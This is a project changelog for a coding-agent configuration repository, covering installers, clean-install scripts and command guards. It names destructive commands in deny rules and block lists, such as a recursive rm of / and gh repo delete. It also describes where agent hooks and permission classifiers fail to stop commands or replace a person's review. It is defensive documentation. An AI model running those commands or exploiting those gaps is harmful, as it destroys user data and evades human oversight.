# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.0.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## Unreleased

### Changed

- HOOKS.md says what the guard ask mode does with calls outside the Bash tool (#1122): a shell loop started with the Monitor tool, a write to a protected settings path and a PowerShell tool command, per mode, and the calls that still prompt under the `auto` profile (a command a `permissions.ask` rule matches, a PowerShell command Claude Code cannot check fully, and any call after the classifier's block limit). The statements come from the Claude Code documentation and were not run. `reference/command-construction` gains a section on these calls with the form to prefer for each, and COMPATIBILITY.md a row for the `Bash` matcher on Monitor commands (Claude Code 2.1.314). No setting, guard or installer changes.

### Fixed

- `scripts/clean-install.sh` and `scripts/clean-install.ps1` no longer remove a tool's own files when they do not install that tool again (#1120). A target counted as installed when its install manifest existed or any file sat at a path the installer writes, and Codex CLI keeps its own settings at several of those paths (`config.toml`, `AGENTS.md`, `rules/default.rules`, `agents/*.toml`). On a Windows machine where Codex CLI was in use and this repository had never installed it, `clean-install.ps1 -DryRun -Tools claude` reported Codex as installed and listed those files for removal, and a run would have installed nothing in their place; by the same rule a `~/.claude/CLAUDE.md` of the user's counted Claude Code as installed under `--tools codex`. A target now counts as installed only when its manifest exists. A target that is cleaned but not installed again loses only what this repository wrote: the files its manifest tracks, edited or not, the `<path>.claude-config` side files, `.full-suite-active`, `settings.json.uninstalled[.<timestamp>]`, the manifest and, for Claude Code, `settings.json` as before. A file at an installer path that its manifest does not track stays and is listed under Left in place, such as a `config.toml` of the user's that the Codex installer kept beside `config.toml.claude-config`. A target that is installed again is cleaned as before, untracked files at installer paths included. An install from before install manifests existed is still cleaned when its tool is selected, and is now left in place when it is not. `tests/scripts/test-clean-install.sh` and `.ps1` gain two cases each, a Codex setup of the user's and a Codex install over the user's `config.toml`, both with Claude Code alone selected (8 checks each; 44 and 42 in all). `docs/install.md` and `docs/guides/CODEX.md` state the rule. Run: the PowerShell test on native Windows and the bash test on Ubuntu under WSL.

## 1.18.0 - 2026-12-05

Tracks: `suite` 1.18.0, `plugin` 2.5.0 (the rename to `common-harness`
and its new description) and `plugin-lite` 1.2.0 (the rename to
`common-harness-lite`); `hooks` 3.0.0 and `settings-schema` 1.17.1 are
unchanged.

### Added

- `scripts/clean-install.sh` and `scripts/clean-install.ps1` bring a machine back to a clean install (#1112). A reinstall and `--uninstall` keep files edited since the install and files of the user's at installer paths; this backs them up, removes them and installs again. For each target cleaned (every one found installed, every one the install selects, and `~/.agents` always) it removes every file the install manifest tracks, edited or not, every file at a path the installer writes, tracked or not, the `<path>.claude-config` side files, `.full-suite-active`, `settings.json.uninstalled[.<timestamp>]`, the manifest and the directories this leaves empty. Each file is first copied to `~/.agents/backups/clean-install-<timestamp>/{claude,codex,agents}/` (`--backup-dir`), and a failed copy stops the run before the first removal. The paths the installer writes come from the installer: it runs once with install type 1 into a scratch `HOME` and `CODEX_HOME` with a stub `claude`, no npm and no memory sync, and the keys of the manifests it writes there are the path set; the removal list is built only from the manifests and that set, never from a directory listing. `~/.claude/settings.json` is backed up and rebuilt by the installer with the user's own keys carried over, or removed with `--reset-settings`. Options: `--tools`, `--yes`, `--dry-run`, `--backup-dir`, `--reset-settings` (`-Tools`, `-Yes`, `-DryRun`, `-BackupDir`, `-ResetSettings`), and on POSIX `--type`, `--guard-ask-mode`, `--codex` and `--codex-only` for `install.sh`; an option the installer would reject stops the run before any change. Without `--yes` and without a terminal nothing is changed. After the install the script runs `verify` and exits with its status. For Codex, `config.toml` and `hooks.json` are written new, so the hook has to be trusted again in `/hooks`. A tool found installed but left out of `--tools` is removed and not installed again, with a warning in the list; for Claude Code its `settings.json` is then backed up and removed as well, because it registers the hooks just removed. `tests/scripts/test-clean-install.sh` (36 cases) and `.ps1` (34 cases) run in scratch HOMEs and are wired into `validate-hooks.yml`, the PowerShell one also on native Windows. `docs/install.md` (Clean Install), `docs/guides/INSTALLATION.md`, `INSTALLATION.ko.md`, `CODEX.md`, `README.md` and `README.ko.md` are updated. Not run: Windows. (#1112)

- The Codex target installs a `config.toml` template and command rules, and a tool compares a hand-made Codex port's guards with the core guards (#1078, second part). The hand-made port was never available, so nothing was copied from it: `adapters/codex/config/config.posix.toml` and `config.windows.toml` set `approval_policy = "on-request"`, `sandbox_mode = "workspace-write"`, `sandbox_workspace_write.network_access = false`, `features.hooks = true` and, on Windows, `windows.sandbox = "elevated"`; `adapters/codex/rules/default.rules` forbids two commands the core guards also block, a recursive `rm` of `/` and `gh repo delete`. Each key and rule was checked against the Codex documentation and `codex-cli 0.172.0` on macOS (`codex --strict-config doctor --json` loads both templates with no startup warning and rejects a copy with a bad value; `codex execpolicy check` loads the rules and gives every example the declared decision); `docs/guides/CODEX.md` lists the guard rules a word prefix cannot state and that stay with the guards alone. The installers write the template as `config.toml` only where none exists, and `rules/default.rules` likewise; `config.toml`, `rules/default.rules`, `AGENTS.md` and `hooks.json` follow one rule: written when missing, replaced when they are the unedited file of an earlier install, otherwise kept with the new version beside them as `<name>.claude-config`. Codex itself edits two of them (trust records in `config.toml`, allowed commands in `default.rules`), after which a reinstall keeps them. `verify` counts the rules when every shipped `prefix_rule` block is in the installed file, reports a `config.toml` that is not the template without counting it, and `--uninstall codex` removes the template and rules only while unedited. `tools/compare-codex-port.sh <port dir>` (or `CODEX_PORT_DIR`) runs the port's `*guard*.sh` scripts as black boxes in the Codex hook contract on the commands of this repository's guard tests and prints a table of the commands the two sides judge differently; without a port it prints `port directory not given: comparison not run`, and a guard outside the contract stops it with `protocol mismatch: comparison not possible`. The comparison itself was not run, so the criterion "the cases of the port's guard tests pass against the shared guards, or each difference is listed with a decision" is not met by this change; it is one command once a port is on the machine. New tests: `tests/scripts/test_codex_config.py` (TOML validity with `tomllib`, documented keys and values, the rules grammar and examples), `tests/scripts/test-codex-rules.{sh,ps1}` (every forbidden example blocked by the core guards through the Codex entry; the `codex execpolicy check` cases print `codex not found: not run` where Codex is not installed, as in CI, and are not counted), `tests/scripts/test-compare-codex-port.sh` (a fake port with a difference in each direction, and guards outside the contract), and four cases for each of the four files in `tests/scripts/test-install-codex.{sh,ps1}`; `validate-hooks.yml` runs them, the PowerShell rules test also on native Windows. `docs/guides/CODEX.md`, `COMPATIBILITY.md`, `docs/THREAT_MODEL.md` (Appendix A: the rules add to the guards), `docs/design/tool-neutral-layout.md` (facts X15, X16, Stage 4 Results), `docs/install.md`, `README.md`, `README.ko.md` and `QUICKSTART.md` are updated. Not run: the templates or rules in a Codex session, anything on Windows against Codex, and the port comparison. (#1078)

- A decision for each of the seven Claude-bound skills (#1084, the decision issue of #1074). `docs/design/tool-neutral-layout.md` gains a Claude-Bound Skills section: a table of the 17 Claude Code features the seven use, each with its Codex equivalent (yes, partly, no or not verified) and the fact, run or document behind it, the count of Claude-only references per skill, and a decision with a reason for each. `soup-inventory` is to be reworded and moved to `core/skills/`; `issue-work`, `pr-work` and `release` are to be split into a shared workflow and a Claude Code part for team mode and session restart; `fleet-orchestrator`, `harness` and `memory-review` stay Claude-only. Each rewrite or split has a follow-up issue (#1100 to #1103). `docs/guides/CODEX.md` lists the workflows not available on Codex and why, and `global/skills/_policy.md` states when a skill may stay tool-specific. No skill file changed, and no tool was run; features that no fact or run in the repository covers are marked not verified and counted as missing.

- An opt-in guard ask mode resolves a confirmation request instead of asking the user (#1094). It is off unless asked for, and the default install is byte for byte the same. With `CLAUDE_GUARD_ASK_MODE=resolve` in the `env` block of `settings.json`, an ask of `dangerous-command-guard` that has a remedy is answered `deny` with the reason and the steps that remove the concern, and the model is told not to ask the user: a reset, checkout, switch or restore on a dirty work tree (stash or commit first), `git clean -f` (preview with `-n`, then stash or remove the named paths), `git push --force` (`--force-with-lease`), `find -delete` and `rm` through `xargs`/`parallel`/`find -exec` (list first, then remove the named paths), a command name or shell text that cannot be inspected (write it literally), and input over the tokenizer budget (split it). A remedy is attached only where the same command, or the safer one it names, is then allowed by the existing rules; a test runs each of those commands through the guard. An ask without a remedy stays an ask: a recursive `rm` outside a session temp directory, of `.`/`..`/a glob/`.git` or of the repository top level, `git stash drop`/`clear`, `git push --delete`, `gh ... delete` and `gh api -X DELETE`. No entry turns an ask into an allow, and no deny verdict changes in any mode (31 deny cases run in each). The installers write the mode only on request: `install.sh --guard-ask-mode ask|resolve|auto`, or `INSTALL_GUARD_ASK_MODE` for `install.sh`, `install.ps1`, `bootstrap.sh` and `bootstrap.ps1`; a reinstall without the option keeps the installed mode, `ask` removes it, and `verify` reports it. `auto` also writes an auto mode profile to the user settings: `permissions.defaultMode: "auto"`, no `disableAutoMode`, `autoMode.classifyAllShell: true`, `soft_deny` rules for the asks without a remedy, and the marker `CLAUDE_GUARD_AUTO_PROFILE=1`; `disableBypassPermissionsMode` stays. Only when the mode is `resolve`, the marker is set and the hook input reports `permission_mode` `auto` do the entries give no decision for an ask without a remedy and for an allow, so that the auto mode classifier judges the call. The marker exists because without `classifyAllShell` an allow rule such as `Bash(git stash:*)` runs a deferred `git stash drop` without the classifier. The core guard keeps its CLI contract (0 allow, 2 block, 3 ask) and writes the remedy on stdout with exit 3; the Codex entry adds the remedy to the block reason of an ask whether the switch is set or not. No `PermissionRequest` hook approves a prompt by rule: approving an unsandboxed command by pattern would remove what the sandbox adds, and `docs/design/permission-event-hooks.md` records the decision. Run with Claude Code 2.1.335 and one model in print mode on macOS: the hook input carries `permission_mode`; a hook `ask` in auto mode is a refusal in print mode and no `PermissionRequest` hook is called; with no decision the classifier judges; an allow rule passes a command without the classifier unless `classifyAllShell` is set; a hook `allow` skips the classifier; in `resolve` mode the model was refused `git reset --hard` on a dirty tree, stashed, and ran it again; with the profile the classifier blocked a `git stash drop` read from a file and allowed one the user asked for in the prompt. What the mode removes is a person's review of the listed commands, and the classifier is a model that can allow what a person would refuse; `docs/THREAT_MODEL.md` (Appendix B) states both, and that `verify` does not notice when `classifyAllShell` is removed while the marker stays. `tests/hooks/test-guard-ask-mode.{sh,ps1}` (53 cases each, swept by the hook runners) and `tests/scripts/test-install-guard-ask-mode.{sh,ps1}` (23 and 18 cases, run by `validate-hooks.yml`) cover the verdict per rule family, the refused-then-allowed path, the deny cases in each mode, the three conditions of the deferral, and the installer and `verify`. Not run: an interactive auto mode session, native Windows, other models. `HOOKS.md` (Guard ask mode), `ENFORCEMENT.md`, `COMPATIBILITY.md`, `QUICKSTART.md` and `docs/guides/CODEX.md` are updated. (#1094)

- Agent roles are written once and each tool's definition file is generated. `core/agents/<name>.md` holds a role's name, description, `writes` (whether it may change files) and instructions for the nine roles; `adapters/claude/agents/<name>.yaml` holds the Claude Code settings (`tools`, `model` and the other frontmatter lines), copied as they are. `tools/gen_agents.py` writes `project/.claude/agents/<name>.md` and the Codex files `adapters/codex/agents/<name>.toml`, which hold only `name`, `description` and `developer_instructions`, because Codex rejects an agent file with a key it does not know (#1076, check 6). The generated Claude Code files differ from the previous ones by one line: a comment naming the sources on line 2, inside the frontmatter, so the body and the loaded prompt are unchanged; no role instruction changed. `sandbox_mode` is not written for Codex: it did not stop an agent from writing (#1076, check 5), so the six read-only roles (`code-reviewer`, `codebase-analyzer`, `dependency-auditor`, `qa-reviewer`, `structure-explorer`, `test-strategist`) say in the first line of their Codex instructions that the limit is not enforced, and `docs/guides/CODEX.md` lists them. The generator fails when a role with `writes: false` is given `Write`, `Edit` or `NotebookEdit`, when a writing role has neither `Write` nor `Edit`, or when a role file has an unknown key. `python3 tools/gen_agents.py --check` exits 2 when a generated file differs from what the generator writes, is missing, or has no role file; `validate-skills.yml` runs it and `tests/scripts/test_gen_agents.py` (14 cases, the TOML ones required in CI). The Codex files are not installed yet (#1083), and `plugin/agents/` stays hand-kept and compared by `check_agents`. Run on macOS: Claude Code 2.1.334 listed the nine roles with the same name, description and tools with and without the comment line; Codex CLI 0.172.0 listed the nine roles from the generated files, declared with `-c agents.<name>.config_file`, without a warning. Not run: starting a Codex agent from a generated file, and discovery under `~/.codex/agents/`. `docs/guides/STRUCTURE.md`, `STRUCTURE.ko.md`, `FEATURES.md`, `FEATURES.ko.md`, `CODEX.md`, `docs/CUSTOM_EXTENSIONS.md`, `docs/design/tool-neutral-layout.md` and the harness `agent-frontmatter-spec.md` say where a role is edited and what is generated. (#1081)

- The installers can register the core command guards for Codex CLI. The target is off unless asked for: `install.sh --codex` adds it to a Claude Code install, `--codex-only` installs it alone, and `INSTALL_CODEX=y|only|n` does the same for `install.sh` and `install.ps1`; `verify.sh --codex`/`--codex-only` and `verify.ps1 -Codex`/`-CodexOnly` check it. It writes only under `$CODEX_HOME` (default `~/.codex`): the entry `adapters/codex/hooks/pre-tool-use.{sh,ps1}` to `hooks/`, the core guards to `hooks/guards/`, the two bash libraries to `hooks/lib/`, and a `hooks.json` with one `PreToolUse` group, matcher `Bash`, that runs the entry; POSIX gets the `.sh` set, Windows the `.ps1` set. It reads and writes nothing under `~/.claude` or `.claude`, does not create `~/.agents` (#1083) and never writes `config.toml`; that is why the registration is a `hooks.json` the installer owns through its manifest rather than a `[hooks]` table. A `hooks.json` the installer did not write is kept and the registration goes to `hooks.json.claude-config` beside it, with merge steps, and `verify` reports it as not registered until it is merged. The entry runs the guards as CLIs, as Claude Code registers them on the same platform (`dangerous-command-guard` and `merge-gate-guard` on POSIX, all four on Windows), and answers with exit codes only: 0 and no output for allow (a note that comes with it is dropped), 2 with the guard's reason on stderr for block, and for ask 2 with the reason and a line that the user has to run the command in their own terminal, because a Codex hook cannot ask and a JSON `ask` lets the command run (#1076). A call that is not `Bash` is allowed; a missing guard, unreadable input, a Bash call without a command, a guard that ends without a verdict and, on POSIX, a missing `jq` block with a reason, so no path exits 2 with empty stderr. Guard rules and reasons are unchanged. Codex runs the hook only after it is trusted in `/hooks`; the install output and `docs/guides/CODEX.md` make that a step of the install. Read in the Codex `rust-v0.172.0` source and not run: the trust hash covers the hook definition, not the script, so a reinstall that changes `hooks.json` needs new trust and one that changes only a guard script keeps it and is not reviewed again by Codex; the installer says which happened. This settles U5 and corrects the design table, which assumed every guard change needs new trust. `verify` reports with certainty only that no trust record exists, and otherwise says it did not check trust, because matching a record needs Codex's own hash; it never fails on trust. Run with `codex-cli 0.172.0` on macOS on 2026-12-02, the entry registered as a session-flag hook with `--dangerously-bypass-hook-trust`: an allowed `touch` ran; a block and an ask did not run, and the guard's reason, with the added line for the ask, reached the model as `Command blocked by PreToolUse hook: <reason>`. `tests/hooks/test-codex-hook.sh` (17 cases) and `.ps1` (18 cases), swept by the hook runners, cover the exit code and stderr of each verdict and each fail-closed path; `tests/scripts/test-install-codex.sh` (21) and `.ps1` (16) install into a scratch home and cover the files, `config.toml` left byte for byte, the registered command run as Codex starts it, a user `hooks.json` kept, `verify` on a fresh, changed and unmerged install, and that a Claude-only install creates no `~/.codex` and writes the same `~/.claude` tree with the target on or off. `validate-hooks.yml` runs both install tests, the PowerShell one also on native Windows, and shellchecks the entry. `docs/guides/CODEX.md` is new; `README.md`, `README.ko.md`, `QUICKSTART.md`, `HOOKS.md`, `COMPATIBILITY.md`, `docs/THREAT_MODEL.md` (Appendix A: guard coverage on Codex, ask as block, no protection before trust, no secret-read guard on POSIX) and `docs/design/tool-neutral-layout.md` (stage table, fact X14, Stage 4 Results) are updated. Not done, because the hand-made Codex port is not available: the comparison of its guards with the core guards, its tests, its `config.toml` templates and `rules/default.rules`; #1078 stays open for them. Run on macOS with bash 3.2 and pwsh 7.7.0, the `.ps1` files converted to CRLF as a Windows checkout has them: `tests/hooks/test-runner.sh` 1778 passed before, 1795 after; `test-runner.ps1` 955 before, 973 after; every other `tests/scripts/test-*` suite, `gen-hooks-md.sh --check`, `test-ci-wiring.sh` and `test-nonstandard-test-wiring.sh` give the same result as before. `test-check-skill-drift.sh`, `tests/memory/run-sync-tests.sh` and `run-validation-tests.sh` fail on the base commit as well and were left alone. Not run: Windows and the installed `hooks.json` against Codex, the `/hooks` trust step, and shellcheck, which is not installed here and runs in CI. (#1078)

- `tests/cross-tool/` holds the fixtures and two runner scripts for the eight checks of #1076, and `docs/design/tool-neutral-layout.md` gains a Run Results section with what Claude Code 2.1.334 and Codex CLI 0.172.0 did on macOS on 2026-12-02. Each hook fixture records its input and returns one fixed answer; the model is asked to run `touch` on a file in a temporary project, and whether the file exists afterwards shows whether the command ran. Both tools block a command when a hook exits 2 with a reason or prints a JSON decision of `deny`, and the reason reaches the model; both pass `tool_name`, `tool_input.command`, `hook_event_name` and `cwd`. They differ in four places. A hook that exits 2 and prints nothing blocks on Claude Code and lets the command run on Codex. A JSON decision of `ask` lets the command run on Codex. A Codex hook that is not trusted is skipped by `codex exec` without a message, and the command runs. Claude Code does not list a skill that exists only under `.agents/skills`, while Codex lists and uses it, Claude-only frontmatter keys included. On Codex, `sandbox_mode = "read-only"` in an agent file did not stop the agent from writing, and an agent file with an unknown key was rejected as a whole. The document names the stage each result affects (#1077, #1078, #1080, #1081) and marks eleven facts as run; six open questions are settled. Not run: a hook whose script changes after it was trusted, because trust is given only in Codex's interactive `/hooks` browser; `~/.agents/skills`, because a fixture may not write outside a temporary directory; and Windows. The runs need the tools signed in and call a model, so they are manual: the runners are registered as `manual` in `tests/nonstandard-test-registry.txt`. (#1076)

- `docs/design/tool-neutral-layout.md` records the layout epic #1074 moves the repository to: a tool-neutral source under `core/`, one adapter per tool under `adapters/`, and the scripts under `tools/`. It gives the target tree, the installed locations for Claude Code and Codex, the order of the stages, and a table of the tool facts each choice rests on. Every fact has its source, the date it was read (2026-12-02) and a mark that says whether it came from documentation or from source; none has been run, which is #1076. Eleven open questions are listed with the stage that settles each, among them whether Claude Code reads `.agents/skills` and what a Codex hook's trust hash covers. Reading the sources again changed four statements of the epic, and the document lists them: only Claude Code documents that it ignores an unknown `SKILL.md` frontmatter key, the claim that Codex expands no import was not found, Gemini CLI stopped serving consumer plans only, and Codex now documents that `sandbox_mode` in an agent file does not override the parent session. It also records that Codex continues a tool call when a hook answers `ask`, which is why a guard verdict of "ask" becomes a block there. `docs/guides/STRUCTURE.md`, `STRUCTURE.ko.md`, `README.md` and `README.ko.md` point to the document. No file under `global/`, `project/` or `plugin/` changes. (#1075)

- `scripts/refresh-doc-index.sh` brings the `size` and `sections` of entries in `docs/.index/manifest.yaml` back in line with documents that changed, so that `validate-doc-index.sh` passes without a full `/doc-index` run. The manifest records each document's byte size and the line of every indexed heading, so a pull request that edits `CHANGELOG.md` or another indexed document has to update it; #1071 and #1072 each failed `validate` once for that reason. When an entry reproduces exactly from the base version of its document (`--base`, default `HEAD`), its sections are rebuilt by the same rule, which adds new headings and drops removed ones. When it does not, because the model indexed only some headings, the indexed headings keep their order and only their line numbers move. An entry whose indexed heading is gone is left untouched and the script exits 1. `size` is the byte length git would commit, so a CRLF working copy of an LF file is measured as CI measures it. `--check` changes nothing and exits 1 when an entry would change. The script writes no title, description, tag, bundle or graph and adds no entry for a new document; that is still `/doc-index`. `validate-doc-index.sh` names the script when it fails. `tests/doc-index/test-refresh-doc-index.sh`, run by `validate-skills.yml`, covers each case. (#1073)

- `scripts/token-audit/token_audit.py` classes each request by the last tool call it makes: `wait`, `coordinate`, `work` or `reply`, with request count, context tokens, uncached input and output per class and per transcript kind, and a list of waits by tool or command prefix. A request reads its whole context again, so one that only waits costs a full context; the new figures show how much of a session goes to that. On the measuring machine, from 2026-11-23 to 2026-12-02 KST, `wait` took 0.9% of the context tokens of 15,837 requests and `coordinate` 3.7%. Only the start of a shell command is matched, so a wait behind `cd` or `&&` counts as `work`. The JSON report gains a `last_action` key and keeps its other keys. (#1071)

### Changed

- The repository is renamed from `kcenon/claude-config` to `kcenon/common_harness`, and its plugins from `claude-config` and `claude-config-lite` to `common-harness` and `common-harness-lite` (#1085, the last stage of #1074). Every URL and `owner/repo` reference outside dated changelog entries and the migration note names the new repository, among them the bootstrap one-liners, the plugin manifests (`name`, `homepage`, `repository`), the marketplace entries, the release links that `check_versions` and `sync_versions` match, the `$id` of the JSON schemas and the issue links; `GITHUB_REPO` of `bootstrap.sh` and `bootstrap.ps1` now defaults to `common_harness`. Prose that names the repository uses the new name; dated records (the audit and review reports, `scripts/memory-sync-issues/`, `.github/.issue-drafts/`, the history in design documents) keep the old name where they describe the past. **Behavior change for plugin users:** a plugin installed under the old name is not renamed in place. Uninstall `claude-config@kcenon-plugins` (or `claude-config-lite@kcenon-plugins`), run `claude plugin marketplace update kcenon-plugins`, and install `common-harness@kcenon-plugins` (or `common-harness-lite@kcenon-plugins`); at project scope the `enabledPlugins` key changes too. These steps were not run against the renamed marketplace. The plugin names use a hyphen because `scripts/schemas/plugin-json.schema.json` allows only `^[a-z0-9][a-z0-9-]*$` and `claude plugin validate` (Claude Code 2.1.336) warns that an underscore name fails the Claude.ai marketplace sync; the marketplace name `kcenon-plugins` holds no repository name and stays. GitHub redirects the old URL after the rename, so existing clones, marketplace entries and `raw.githubusercontent.com` downloads keep reaching the repository; the redirect ends if a new repository is ever created under the old name. This change goes to `develop`: the bootstrap one-liner downloads `bootstrap.sh` from `main`, which holds the old name until the next release. Identifiers that an existing install holds keep the old name, because renaming them would break `verify`, the preservation of user edits or a reinstall: the `<name>.claude-config` files the Codex target writes beside `hooks.json`, `AGENTS.md`, `config.toml` and `rules/default.rules`; the `# --- claude-config <hook> (prepended <date>) ---` marker in merged git hooks; the `~/claude_config_backup` clone directory (`INSTALL_DIR`); `CLAUDE_CONFIG_BOOTSTRAP_TEST_MODE`; and `CLAUDE_CONFIG_DIR`, which is Claude Code's own variable. `scripts/memory-sync.sh` and `project/.claudeignore` take a clone directory named `common_harness` beside the old `claude-config`. `docs/install.md` (Repository Rename) is the migration note: the steps for a clone and a plugin, the kept identifiers with the reason for each, and the changes `kcenon/claude_code_agent` (the plugin name is a literal in its code), `kcenon/claude-memory` and `kcenon/kcenon` need; `docs/CLAUDE_DOCKER_CONTRACT.md` lists the changes for `kcenon/claude-docker` and keeps every invariant. `docs/design/tool-neutral-layout.md` marks the stage and the epic done; the Stage 4 port comparison stays not run. The test expectations that pinned the old URL (`tests/scripts/test-check-versions.{sh,ps1}`, `tests/scripts/test_readme_lint.py`) and the log line of `hooks/install-hooks.sh` (`tests/hooks/test-merge-installation.sh`) follow the rename. (#1085)

- The display names present the repository as Common Harness, a general-purpose configuration for coding agents, where they still said Claude configuration. Changed: the titles of `README.md` (`Common Harness: General-Purpose Agent Configuration`) and `README.ko.md` and the line under each, the sentence that introduces What You Get, the opening line of `QUICKSTART.md` and the title of `HOOKS.md`; the banners and header comments of `bootstrap.{sh,ps1}` and of `install`, `verify`, `backup`, `sync`, `validate_skills` and `init-project` (`.sh` and `.ps1`) and `spec_lint.sh` under `scripts/`, for example `Common Harness Auto-Installer` for `Claude Configuration Auto-Installer`, with each boxed banner centered again in the width of its border; the `description` of the `common-harness` plugin in `plugin/.claude-plugin/plugin.json` and `.claude-plugin/marketplace.json`, and the marketplace's own `description`; and the workflow name in the auto-sync example of `docs/guides/INSTALLATION.md` and `INSTALLATION.ko.md`. The banner assertion of `tests/scripts/test-spec-lint.{sh,ps1}` follows. Text that states a fact about Claude Code (restart it, its paths, its settings) stays, and so does every identifier an install holds: `~/.claude`, `CLAUDE.md`, the `CLAUDE_*` variables and the names kept under Repository Rename in `docs/install.md`.

- The installers install the shared tree once and an adapter for each chosen tool (#1083, stage 9 of #1074). **Behavior change: without a tool selection an install now takes the tools found on the machine, so an unattended install on a machine with Codex CLI on `PATH` (or an earlier Codex install by this repository) also installs the Codex adapter under `~/.codex`. Pass `--tools claude` (`INSTALL_TOOLS=claude`) to keep the old result.** When no tool is found the selection is Claude Code, as before. The selection is `--tools claude,codex` for `scripts/install.sh` and `bootstrap.sh`, `-Tools` for `scripts/install.ps1`, and `INSTALL_TOOLS` for all four; there is no prompt. `--codex`, `--codex-only` and `INSTALL_CODEX=y|only|n` stay as aliases (`claude,codex`, `codex`, `claude`), and `--tools` wins over them. With `install.sh` and `bootstrap.sh` an install type given by `--type` or `INSTALL_TYPE` adds Claude Code to a detected selection. A detected Codex without `jq` is skipped with a warning on POSIX; an asked-for one stops the run before anything is written, as before. Every selection installs `~/.agents/` (`instructions.md`, `rules/`, `skills/`) through the one function that wrote it, under its own manifest; a file edited there is kept as before and is now named after the run. **`--codex-only` now writes `~/.agents/`**, which it did not before, because the issue asks for the shared tree under each chosen tool; with no `CONTENT_LANGUAGE` it renders the policy a Claude Code install recorded in `~/.claude/settings.json`, so it does not re-render the file `~/.claude/CLAUDE.md` imports. The Codex adapter also copies the nine agent roles to `~/.codex/agents/`. `verify.sh --tools` and `verify.ps1 -Tools` check the shared tree and each named adapter and print a count line per part; without a selection they check the tools whose install manifest exists. `install.sh --uninstall claude|codex` (`install.ps1 -Uninstall`, `UNINSTALL_TOOL`) removes one adapter by its manifest: unedited files are deleted, edited ones kept and named, `~/.agents/` and the other tool stay; for Claude Code `settings.json` is moved to `settings.json.uninstalled`, and for Codex `config.toml` is kept. The guards stay in each tool's hook directory and are not moved to `~/.agents/guards/`, because that would change the hook paths Claude Code runs (`docs/design/tool-neutral-layout.md`, Stage 9 Results). `tests/scripts/test-install-tools.sh` (50 cases) and `.ps1` (36 cases) cover the four acceptance criteria in scratch HOMEs and are run by `validate-hooks.yml`, the PowerShell one also on native Windows. The test of #1078 `codex-only install writes no ~/.agents` now checks the opposite, and the two Codex installer tests take `codex` and `claude` off `PATH` so detection does not depend on the machine; six other installer suites (five bash, one PowerShell) set `INSTALL_TOOLS=claude` for the same reason, with no expectation changed. `docs/install.md`, `docs/guides/INSTALLATION.md`, `INSTALLATION.ko.md`, `CODEX.md`, `QUICKSTART.md`, `README.md`, `README.ko.md`, `PREREQUISITES.md` and `docs/design/tool-neutral-layout.md` are updated. Not run: Windows, and Claude Code or Codex sessions against the installed tree. (#1083)

- `release` is split into a shared workflow and a Claude Code part (#1103, the last of the four follow-ups of #1084), with the overlay of #1101. The solo flow moved to `core/skills/release/` with `reference/error-handling.md`; the Claude Code part in `adapters/claude/skills/release/` holds team mode (`reference/team-mode.md`, unchanged). In the shared files the six lines of `SKILL.md` that named a Claude Code tool, path or command now name the action, as in #1101 and #1102: "ask the user to choose", the `gh` invariant of the tool's instruction file, where it has one, `../pr-work/` for the two paths into `pr-work`, `_shared/invariants.md` in the skills directory, where the install provides it, and "a loop that re-runs it". Where the Claude Code part is absent, `--team` runs solo mode with a notice; the Agent Teams row of `reference/error-handling.md` says the same. The skill is still written for the version tracks of this repository. The Claude Code copy keeps its path and files; it differs from before only in those reworded lines. The global install copies the shared skill to `~/.agents/skills/` as well, with `agents/openai.yaml`. `core/skills/` now holds 27 skills and `adapters/claude/skills/` three, besides the three Claude Code parts. `docs/guides/CODEX.md` names `research` naming `harness` as its example of a shared skill that names a Claude-only one. Not run: the skill in a Codex session or end to end in Claude Code.

- `pr-work` is split into a shared workflow and a Claude Code part (#1102, a follow-up of #1084), with the overlay of #1101. The solo and batch workflows, `--inline` included, moved to `core/skills/pr-work/` with six of the seven reference files; the Claude Code part in `adapters/claude/skills/pr-work/` holds team mode (`reference/team-mode.md`, unchanged), the session restart of `--auto-restart` (`reference/auto-restart.md`, with the `.claude/resume.md` path and the paragraphs moved from `reference/batch-mode.md`) and the note of Step 8 on how `gh` runs outside the Claude Code sandbox through `sandbox.excludedCommands` (`reference/gh-sandbox.md`). In the shared files the lines that named a Claude Code tool, path or command now name the action, as in #1101; the background build and CI watch of `reference/build-verification.md` run in the background when the tool can, otherwise in the foreground, and `ci-fix`, `issue-create` and `evidence-pack` are named by `../<name>/`. Where the Claude Code part is absent, `--team` runs solo mode, `--auto-restart` is ignored with a notice, and Step 8 follows the `gh` invariant of the tool's instruction file. The Claude Code copy keeps its path, so `~/.claude/skills/_internal/pr-work/reference/build-verification.md`, which `global/CLAUDE.md` and `release` name, still resolves; it gains `reference/auto-restart.md` and `reference/gh-sandbox.md` and differs from before only in those reworded and moved lines. The global install copies the shared skill to `~/.agents/skills/` as well, with `agents/openai.yaml`. `core/skills/` now holds 26 skills and `adapters/claude/skills/` four, besides the two Claude Code parts. Not run: the skill in a Codex session or end to end in Claude Code.

- `issue-work` is split into a shared workflow and a Claude Code part (#1101, a follow-up of #1084). The solo and batch workflows, `--inline` included, moved to `core/skills/issue-work/` with the ten scripts and five of the six reference files; team mode (`reference/team-mode.md`, unchanged) and the session restart of `--auto-restart` (`reference/auto-restart.md`, with the `.claude/resume.md` path and the paragraphs moved from `reference/batch-mode.md`) stay in `adapters/claude/skills/issue-work/`. Such a directory, with the name of a shared skill and no `SKILL.md`, is an overlay: `tools/gen_skills.py` adds its files to the Claude Code copy only, and rejects an overlay that holds a `SKILL.md` or a file with the path of a shared file. In the shared files the lines that named a Claude Code tool, path or command now name the action: "ask the user to choose", "delegate to a fresh subagent", the scripts by `$SKILL_DIR/scripts/`, the `gh` invariant of the tool's instruction file, the team cleanup and the resume file by name, "a loop that re-runs it". Where the Claude Code part is absent, `--team` runs solo mode and `--auto-restart` is ignored with a notice. The Claude Code copy keeps its path and gains `reference/auto-restart.md`; it differs from before only in those reworded and moved lines. The global install copies the shared skill to `~/.agents/skills/` as well, with `agents/openai.yaml`. The ten scripts and their tests are unchanged. `core/skills/` now holds 25 skills. Not run: the skill in a Codex session or end to end in Claude Code.

- `soup-inventory` is a shared skill (#1100, the first follow-up of #1084). It moved from `adapters/claude/skills/` to `core/skills/soup-inventory/`; six lines of its `SKILL.md` that named a `~/.claude/skills/_internal/` path or `/loop` now name the sibling skill by its relative path and "a loop that re-runs it", and the three reference files are byte for byte the same. The global install copies it to `~/.agents/skills/` as well, with `agents/openai.yaml` so that Codex runs it only when it is named. The Claude Code copy keeps its path, name and files. `core/skills/` now holds 24 skills and `adapters/claude/skills/` six.

